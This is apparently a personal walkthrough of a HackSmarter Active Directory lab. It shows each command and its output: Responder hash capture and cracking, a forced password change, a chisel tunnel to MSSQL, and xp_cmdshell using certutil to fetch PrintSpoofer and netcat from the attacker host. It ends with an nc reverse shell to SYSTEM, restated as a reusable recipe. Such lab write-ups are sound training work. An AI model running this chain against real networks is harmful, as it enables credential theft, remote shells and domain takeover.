# Attacktive Directory
- Platform:  HACKSMARTER
- Link: https://www.hacksmarter.org/courses/7ee340aa-68ab-47da-b529-1590a71df378/take/32---enumeration
- OS: 
- Tags: AD

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.


DOMAIN=hack.smarter
IP=10.1.237.141
USER=
PASS=

## Enumeration 

#### Found writable share 

```
nxc smb $IP -u '' -p '' --shares                                                      
SMB         10.1.237.141    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hack.smarter) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.237.141    445    DC01             [+] hack.smarter\: 
SMB         10.1.237.141    445    DC01             [*] Enumerated shares
SMB         10.1.237.141    445    DC01             Share           Permissions     Remark
SMB         10.1.237.141    445    DC01             -----           -----------     ------
SMB         10.1.237.141    445    DC01             ADMIN$                          Remote Admin
SMB         10.1.237.141    445    DC01             C$                              Default share
SMB         10.1.237.141    445    DC01             IPC$                            Remote IPC
SMB         10.1.237.141    445    DC01             NETLOGON                        Logon server share 
SMB         10.1.237.141    445    DC01             Share           READ,WRITE      
SMB         10.1.237.141    445    DC01             SYSVOL                          Logon server share 

```

#### Responder Poison, put malicious link and listening

```
bob.ross::HACK:6bbb4b7dd671264e:AFB47F1C99C04F99F1D6EC38FC425CC4:010100000000000000B51B5CD997DD0120A95827230C361700000000020008004D004B004F004A0001001E00570049004E002D0032005900530034004100520045003000440038004F0004003400570049004E002D0032005900530034004100520045003000440038004F002E004D004B004F004A002E004C004F00430041004C00030014004D004B004F004A002E004C004F00430041004C00050014004D004B004F004A002E004C004F00430041004C000700080000B51B5CD997DD010600040002000000080030003000000000000000010000000020000080995B5BFCA5A8A7DF6DE9C630F44682E4E0EA5C1C77C6EC26C333677BCCDA790A001000000000000000000000000000000000000900260063006900660073002F00310030002E003200300030002E003100340038002E003200310030000000000000000000
```

#### Crack!!!

```
john hash_ntlm --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 5 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
137Password123!@# (bob.ross)     
1g 0:00:00:03 DONE (2026-12-29 21:16) 0.2597g/s 3447Kp/s 3447Kc/s 3447KC/s 14822156..13761619040
Use the "--show --format=netntlmv2" options to display all of the cracked passwords reliably
Session completed. 

```

DOMAIN=hack.smarter
IP=10.1.237.141
USER=bob.ross
PASS='137Password123!@#'

#### BloodHound

```
nxc ldap $IP -u $USER -p $PASS -d $DOMAIN --bloodhound --collection all --dns-server $IP
LDAP        10.1.237.141    389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:hack.smarter) (signing:None) (channel binding:No TLS cert) 
LDAP        10.1.237.141    389    DC01             [+] hack.smarter\bob.ross:137Password123!@# 
LDAP        10.1.237.141    389    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
LDAP        10.1.237.141    389    DC01             Resolved collection methods: container, trusts, rdp, psremote, objectprops, localadmin, dcom, acl, session, group
LDAP        10.1.237.141    389    DC01             Done in 1M 5S
LDAP        10.1.237.141    389    DC01             Compressing output into /home/kali/.nxc/logs/DC01_10.1.237.141_2026-12-29_212037_bloodhound.zip
```

#### General All
![](assets/Pasted%20image%2020261229212803.png)

#### Force Change Alice.wonderland's Password

```
nxc smb "$IP" -u "$USER" -p "$PASS" -M change-password -o USER="$TUSER" NEWPASS=NewPass123!
/usr/lib/python3/dist-packages/lsassy/impacketfile.py:90: SyntaxWarning: 'return' in a 'finally' block
  return True
SMB         10.1.237.141    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hack.smarter) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.237.141    445    DC01             [+] hack.smarter\bob.ross:137Password123!@# 
SMB         10.1.237.141    445    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
CHANGE-P... 10.1.237.141    445    DC01             [+] Successfully changed password for Alice.wonderland

```



#### Get the remote privilege

![](assets/Pasted%20image%2020261229213158.png)

## Initial Access 

## Post Exploitation 

#### Found Pivot Listening Port 1433 MSSQL

```
vil-WinRM* PS C:\Users\alice.wonderland\desktop> netstat -ano | findstr LISTENING
  TCP    0.0.0.0:88             0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       916
  TCP    0.0.0.0:389            0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:464            0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:593            0.0.0.0:0              LISTENING       916
  TCP    0.0.0.0:636            0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:3268           0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:3269           0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       396
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:9389           0.0.0.0:0              LISTENING       3380
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       564
  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       1220
  TCP    0.0.0.0:49667          0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:49671          0.0.0.0:0              LISTENING       1692
  TCP    0.0.0.0:49672          0.0.0.0:0              LISTENING       2572
  TCP    0.0.0.0:49675          0.0.0.0:0              LISTENING       1916
  TCP    0.0.0.0:49676          0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:49679          0.0.0.0:0              LISTENING       2916
  TCP    0.0.0.0:49703          0.0.0.0:0              LISTENING       652
  TCP    0.0.0.0:49721          0.0.0.0:0              LISTENING       2036
  TCP    0.0.0.0:49830          0.0.0.0:0              LISTENING       3424
  TCP    10.1.237.141:53        0.0.0.0:0              LISTENING       2036
  TCP    10.1.237.141:139       0.0.0.0:0              LISTENING       4
  TCP    127.0.0.1:53           0.0.0.0:0              LISTENING       2036
  TCP    ==127.0.0.1:1433==         0.0.0.0:0              LISTENING       4228


```


#### Test-NetConnection: only 127.0.0.1 can access the port
```
*Evil-WinRM* PS C:\Users\alice.wonderland\Documents> Test-NetConnection 10.1.237.141 -Port 1433
 
Warning: TCP connect to (10.1.237.141 : 1433) failed


ComputerName           : 10.1.237.141
RemoteAddress          : 10.1.237.141
RemotePort             : 1433
InterfaceAlias         :
SourceAddress          :
PingSucceeded          : True
PingReplyDetails (RTT) : 0 ms
TcpTestSucceeded       : False



*Evil-WinRM* PS C:\Users\alice.wonderland\Documents> Test-NetConnection 127.0.0.1 -Port 1433


ComputerName     : 127.0.0.1
RemoteAddress    : 127.0.0.1
RemotePort       : 1433
InterfaceAlias   :
SourceAddress    :
TcpTestSucceeded : True

```

### Pivot the port with Chisel

#### Take One Kali Terminal  as Chisel  as Server

```
chisel server -p 8088 --reverse
2026/12/30 10:31:19 server: Reverse tunnelling enabled
2026/12/30 10:31:19 server: Fingerprint iMNJI+kPnS4TrcBpEGxV17rw02S4TJgRaWPVKAR2hnc=
2026/12/30 10:31:19 server: Listening on http://0.0.0.0:8088
2026/12/30 10:34:14 server: session#1: Client version (1.12.0) differs from server version (1.12.0~rc2-0kali1)
2026/12/30 10:34:14 server: session#1: Open (user=- addr=10.1.237.141:49801 remotes=R:0.0.0.0:1433:127.0.0.1:1433)
2026/12/30 10:34:14 server: session#1: tun: proxy#R:1433=>1433: Listening

```

#### Reverse to the server in windows terminal

```
Evil-WinRM* PS C:\Users\alice.wonderland\desktop> .\chisel.exe client 10.200.148.210:8088 R:1433:127.0.0.1:1433 
chisel.exe : 2026/12/29 18:34:10 client: Connecting to ws://10.200.148.210:8088
    + CategoryInfo          : NotSpecified: (2026/12/29 18:3...00.148.210:8088:String) [], RemoteException
    + FullyQualifiedErrorId : NativeCommandError
2026/12/29 18:34:13 client: Connected (Latency 518.9612ms)
```

#### Access to MSSQL

```
impacket-mssqlclient HACK/alice.wonderland:'NewPass123!'@127.0.0.1 -windows-auth -port 1433 
/usr/lib/python3/dist-packages/impacket/mssql/version.py:182: SyntaxWarning: 'return' in a 'finally' block
  return string
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC01\SQLEXPRESS): Line 1: Changed database context to 'master'.
[*] INFO(DC01\SQLEXPRESS): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2019 RTM (15.0.2000)
[!] Press help for extra shell commands
SQL (HACK\alice.wonderland  dbo@master)> 

```

## Lateral Movement

##### Use a few code we  basically attain anther terminal, and the SeImpersonatePrivilege is stand out

```
SQL (HACK\alice.wonderland  dbo@master)> xp_cmdshell whoami
output                        
---------------------------   
nt service\mssql$sqlexpress   
NULL                          
SQL (HACK\alice.wonderland  dbo@master)> xp_cmdshell whoami /priv
output                                                                             
--------------------------------------------------------------------------------   
NULL                                                                               
PRIVILEGES INFORMATION                                                             
----------------------                                                             
NULL                                                                               
Privilege Name                Description                               State      
============================= ========================================= ========   
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled   
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled   
SeMachineAccountPrivilege     Add workstations to domain                Disabled   
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled    
SeManageVolumePrivilege       Perform volume maintenance tasks          Enabled    
SeImpersonatePrivilege        Impersonate a client after authentication Enabled    
SeCreateGlobalPrivilege       Create global objects                     Enabled    
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled   
NULL                                                                               
SQL (HACK\alice.wonderland  dbo@master)> 

```

DOMAIN=hack.smarter
IP=10.1.237.141
USER=Alice.wonderland
PASS='NewPass123!'

## Privilege Escalation 

#### Upload the spoofer and nc ,and Execute

```
SQL (HACK\alice.wonderland  dbo@master)> EXEC xp_cmdshell 'certutil -urlcache -split -f http://10.200.148.210/PrintSpoofer64.exe C:\Users\Public\PrintSpoofer.exe'; 
output                                                
---------------------------------------------------   
****  Online  ****                                    
  0000  ...                                           
  6a00                                                
CertUtil: -URLCache command completed successfully.   
NULL                                                  
SQL (HACK\alice.wonderland  dbo@master)> EXEC xp_cmdshell 'certutil -urlcache -split -f http://10.200.148.210/nc.exe C:\Users\Public\nc.exe'; 
output                                                
---------------------------------------------------   
****  Online  ****                                    
  0000  ...                                           
  e800                                                
CertUtil: -URLCache command completed successfully.   
NULL                                                  
SQL (HACK\alice.wonderland  dbo@master)> EXEC xp_cmdshell 'C:\Users\Public\PrintSpoofer.exe -c "C:\Windows\System32\cmd.exe /c C:\Users\Public\nc.exe 10.200.148.210 443 -e cmd.exe"'; 
output                                        
-------------------------------------------   
[+] Found privilege: SeImpersonatePrivilege   
[+] Named pipe listening...                   
[+] CreateProcessAsUser() OK  
```

#### Get the administrator privilege

```
c:\Users\Administrator\Desktop>whoami /groups
whoami /groups

GROUP INFORMATION
-----------------

Group Name                                  Type             SID                                            Attributes                                                     
=========================================== ================ ============================================== ===============================================================
BUILTIN\Administrators                      Alias            S-1-5-32-544                                   Enabled by default, Enabled group, Group owner                 

```
## Flags  

**Try youself**
## Takeaway 

### Important sucecssful case

```
一下是成功案例
上传 PrintSpoofer
```
EXEC xp_cmdshell 'certutil -urlcache -split -f http://KALI_IP:8000/PrintSpoofer64.exe C:\Users\Public\PrintSpoofer.exe';
上传nc
```
EXEC xp_cmdshell 'certutil -urlcache -split -f http://KALI_IP:8000/nc.exe C:\Users\Public\nc.exe';
```
执行， 注意cmd 是当前shell的路径， nc和PrintSpoofer 都用绝对路径运行（这个shell cd 出不去的，所以都用绝对路径）
```
EXEC xp_cmdshell 'C:\Users\Public\PrintSpoofer.exe -c "C:\Windows\System32\cmd.exe /c C:\Users\Public\nc.exe KALI_IP 443 -e cmd.exe"';
```

## References